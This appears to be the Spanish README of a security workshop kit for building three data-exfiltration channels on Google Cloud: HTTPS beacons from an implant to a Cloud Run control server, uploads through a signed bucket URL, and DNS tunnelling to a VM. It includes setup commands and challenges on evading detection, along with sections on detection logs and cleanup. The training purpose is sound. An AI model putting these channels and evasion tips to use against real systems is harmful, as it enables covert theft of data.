# Operación Exfil — kit del taller

**Sacar los datos sin que nadie levante la vista. Todo en GCP, todo con Python estándar.**

Tres canales de exfiltración, del menos al más sigiloso. Los construyes en orden
y al final miras tus propios logs: ¿cuáles habrías detectado?

| Canal | Técnica | Servicio GCP | ¿Qué ve el firewall? |
|-------|---------|--------------|----------------------|
| 1 | Entrega directa al Centro de Control | Cloud Run | HTTPS a `*.run.app` |
| 2 | Enlace firmado a un bucket | Cloud Storage | HTTPS a `storage.googleapis.com` — una app normal |
| 3 | Trozos escondidos en consultas DNS | VM e2-micro (buzón UDP 53) | "solo DNS"… que no es solo DNS |

## Contenido

- `servidor/` — CENTRO DE CONTROL (consola web + recepción de paquetes)
- `canal1/` — implante con señales de vida + entrega automática
- `canal2/` — entrega por enlace firmado (`preparar_bucket.sh` lo genera)
- `canal3/` — entrega por DNS (`emisor.py` y `colector.py`)

## Requisitos

Solo Python 3 y una cuenta de Google. Para los canales 2 y 3, el SDK de `gcloud`.

---

# PRÁCTICA EN CASA — paso a paso desde cero

## Parte A · Tu proyecto GCP (10 min, una sola vez)

1. Entra a <https://console.cloud.google.com> con una cuenta **@gmail.com personal**.
2. Acepta la prueba gratuita si aparece ($300 USD / 90 días; con tarjeta la
   verificación es instantánea — solo una retención temporal de ~$1).
3. Selector de proyecto (arriba a la izquierda) → **Nuevo proyecto** →
   nombre sugerido: `lab-exfil` → Crear.
4. Instala el SDK: <https://cloud.google.com/sdk/docs/install>
5. En tu terminal:

```bash
gcloud init                 # tu cuenta → proyecto lab-exfil → región us-central1
gcloud services enable run.googleapis.com cloudbuild.googleapis.com \
  artifactregistry.googleapis.com compute.googleapis.com
```

Si `gcloud init` se queja de facturación: Consola → Facturación → vincular el
proyecto a tu cuenta de prueba (o `gcloud billing projects link …`).

## Parte B · Publica tu Centro de Control (5 min)

```bash
cd servidor
gcloud run deploy centro-control --source . --region us-central1 --allow-unauthenticated
```

Te devuelve una URL como `https://centro-control-abc123-uc.a.run.app`.
Ábrela en el navegador: verás el centro con 0 implantes. **Copia esa URL.**

> El primer deploy tarda 3-5 min (Google construye el contenedor). Los
> siguientes tardan menos de un minuto.

## Parte C · Canal 1 — entrega directa (5 min)

1. Edita `canal1/implante.py`: pega tu URL en `CENTRO = "..."`.
2. Ejecuta desde la carpeta `canal1`:

```bash
python3 implante.py
```

3. Recarga el Centro de Control: tu nombre aparece en la tabla y, segundos
   después, el contenido de `tesoro.txt` aterriza en "PAQUETES RECIBIDOS".
4. Juega: deja el implante corriendo y edita `tesoro.txt` — bórralo y vuélvelo
   a crear con otro contenido para ver una segunda entrega (reinicia el implante).

**Pregunta para pensar:** si esto corriera en la laptop de un empleado,
¿qué vería el equipo de redes? Respuesta: HTTPS al puerto 443 hacia un
dominio de Google con candado válido. Exactamente igual que cualquier app.

## Parte D · Canal 2 — disfraz de app legítima (5 min)

1. Genera el enlace firmado (dura 1 hora):

```bash
bash canal2/preparar_bucket.sh
```

2. Copia el enlace larguísimo que imprime y, desde la carpeta `canal2`:

```bash
python3 subir.py "https://storage.googleapis.com/...tu-enlace..."
```

3. Verifica en la consola web: Cloud Storage → tu bucket `exfil-lab-…` →
   ahí está `tesoro.txt`.

**Pregunta para pensar:** el código no tiene usuario ni contraseña. El enlace
ES la llave — y a los ojos del firewall fue una app cualquiera hablando con
Google Cloud. ¿Cómo detectarías esto? (Pista: Data Access logs del bucket.)

## Parte E · Canal 3 — escondido en el DNS (10 min)

Primero pruébalo en tu propia máquina (dos terminales):

```bash
# terminal 1
cd canal3 && python3 colector.py

# terminal 2
cd canal3 && python3 emisor.py
```

Verás los trozos llegar y el archivo reconstruirse en `botin-dns.txt`.
Compara: `diff tesoro.txt botin-dns.txt` → idénticos.

Después, el montaje real en GCP:

```bash
# 1. La VM buzón (e2-micro entra en el free tier)
gcloud compute instances create buzon \
  --zone=us-central1-a --machine-type=e2-micro \
  --image-family=debian-12 --image-project=debian-cloud

# 2. Abrir el puerto de DNS
gcloud compute firewall-rules create dns-abierto \
  --allow=udp:53 --source-ranges=0.0.0.0/0

# 3. Subir y encender el colector
gcloud compute scp canal3/colector.py buzon:~/ --zone=us-central1-a
gcloud compute ssh buzon --zone=us-central1-a
# ya dentro de la VM:
sudo PUERTO=53 nohup python3 colector.py > buzon.log 2>&1 &
exit
```

4. Anota la IP externa de la VM (`gcloud compute instances list`).
5. Edita `canal3/emisor.py`: `BUZON = "TU-IP"` y `PUERTO = 53`.
6. Ejecuta `python3 emisor.py` y mira el resultado en la VM:

```bash
gcloud compute ssh buzon --zone=us-central1-a --command="cat botin-dns.txt"
```

**Pregunta para pensar:** nunca hubo una conexión directa entre emisor y
colector — solo consultas DNS. Por eso el DNS es el canal favorito cuando
todo lo demás está bloqueado.

## Parte F · El espejo: mira tus propios logs

Esto es lo más importante. Todo lo que hiciste dejó rastro en TU proyecto:

1. **Cloud Run:** consola → Cloud Run → `centro-control` → pestaña LOGS.
   Cada señal y cada entrega están ahí, con IP y hora.
2. **Cloud Storage:** activa Data Access logs (IAM → Auditoría) y vuelve a
   correr el canal 2: ahora la lectura/escritura del bucket queda registrada.
3. **DNS:** consola → Redes VPC → Registros de flujo; y en la VM,
   `sudo tcpdump -i ens4 udp port 53 -n` muestra las consultas llegando.

El oficio completo es este ciclo: **construyes el ataque → miras qué rastro
dejó → escribes la detección → modificas el ataque para evadirla.**

## Retos para seguir practicando

- [ ] **Jitter:** cambia el `time.sleep(7)` fijo por `time.sleep(random.uniform(3, 12))`.
      ¿Por qué dificulta la detección?
- [ ] **Cifra el paquete:** antes del base64 del canal 1, cifra con una clave
      (hasta `zip` con contraseña sirve). El Centro ya no puede ver el preview.
- [ ] **Trozos variables:** en el canal 3, usa tamaños aleatorios de trozo.
- [ ] **El cuarto canal:** ¿se te ocurre exfiltrar por comentarios en una issue
      pública de GitHub? (No lo construyas contra repos ajenos — piénsalo.)
- [ ] **Escribe la detección:** una regla (aunque sea en papel) que atrape cada
      canal. Luego modifica tu código para evadir tu propia regla.

## Limpieza total (importante — para no gastar créditos)

```bash
gcloud run services delete centro-control --region us-central1 --quiet
gcloud storage rm -r gs://exfil-lab-*
gcloud iam service-accounts delete firmante@TU-PROYECTO.iam.gserviceaccount.com --quiet
gcloud compute instances delete buzon --zone=us-central1-a --quiet
gcloud compute firewall-rules delete dns-abierto --quiet
```

Verifica en la consola que no queden servicios. Costo del laboratorio
completo: centavos, cubiertos por la prueba gratuita.

## Nota ética

Este kit es para aprender defensa construyendo. Los "datos robados" son
archivos señuelo y todo viaja entre tus propias máquinas y tu propio
proyecto. Úsalo solo en tus propias cuentas y laboratorios.
